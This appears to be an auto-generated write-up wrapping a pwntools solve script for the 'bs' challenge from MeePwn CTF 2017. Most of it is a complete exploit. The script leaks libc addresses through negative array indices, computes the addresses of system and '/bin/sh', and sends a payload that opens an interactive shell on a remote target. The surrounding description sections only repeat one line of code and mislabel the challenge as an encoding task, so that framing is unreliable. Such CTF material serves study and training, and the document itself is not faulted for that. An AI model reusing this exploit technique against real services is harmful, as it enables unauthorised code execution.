# bs

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1B05FF05DD57361B`
> Repository: bigbearattt/MeePwn-CTF-2017
> Original path: bs/solve.py
> Source: https://github.com/bigbearattt/MeePwn-CTF-2017/blob/7efb330bf89aada831e316771f3a6dff5131150b/bs/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** MeePwn CTF 2017
**Difficulty:** 

## Description

libc = ELF('/usr/lib/libc.so') r = process('./bit')

## Concept

libc = ELF('/usr/lib/libc.so') r = process('./bit')

## Objective

Use the documented bs script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- bs
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

libc = ELF('/usr/lib/libc.so') r = process('./bit')

**Expected:** The script's inputs and assumptions match the target.

### exploitation: bs

Run the documented bs script with challenge-specific values.

```python
from pwn import *

exit = 0x0804B01C
array = 0x0804B060
leakaddr = 0x080488CE
read = 0x08048430
libc = ELF('libc6_2.24-3ubuntu2.2_i386.so')
r = remote('{target_ip}', 31335)
# libc = ELF('/usr/lib/libc.so')
# r = process('./bit')
r.recvuntil(':')
r.sendline('chung')
r.recvuntil(':')
r.sendline('-65536')
r.recvuntil('?')
r.sendline('120')
r.recvline()
for i in range(120):
	r.sendline(str(0))
r.sendline('-38')
txt = r.recvline_startswith('0x')
print txt
leak = int('0'+txt[2:],16)
print leak
r.sendline('-20')
txt = r.recvline_startswith('0x')
print "print: "+txt
r.sendline('-18')
txt = r.recvline_startswith('0x')
print "puts: "+txt
r.sendline('-14')
txt = r.recvline_startswith('0x')
setbuf = int('0'+txt[2:],16)
print "setvbuf: %s" %hex(setbuf)
r.sendline('-13')
txt = r.recvline_startswith('0x')
scanf = int('0'+txt[2:],16)
print "__isoc99_scanf: %s" %hex(scanf)
baseaddr = scanf - libc.symbols['__isoc99_scanf']
print "base addr: %s" %hex(baseaddr)
system = baseaddr + libc.symbols['system']
sh = baseaddr + next(libc.search('/bin/sh\x00'))
print "system: %s" %hex(system)
print "sh: %s" %hex(sh)
r.sendline('-1')
r.recvuntil('find')
r.sendline(str(leak))
print r.recvuntil('!!!\n')
for i in range(25):
	r.recvuntil('?')
	r.sendline('n')
print r.recvuntil('?')
r.sendline('y')
print r.recvuntil('value')
r.sendline(str(leakaddr))
r.recvuntil('?')
r.sendline('y')
r.recvuntil('value')
r.sendline('q'*0x15+'a'*4+p32(system)+p32(sh)*2)
r.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `bigbearattt/MeePwn-CTF-2017`
- Path: `bs/solve.py`
- Commit: `7efb330bf89aada831e316771f3a6dff5131150b`
- URL: https://github.com/bigbearattt/MeePwn-CTF-2017/blob/7efb330bf89aada831e316771f3a6dff5131150b/bs/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
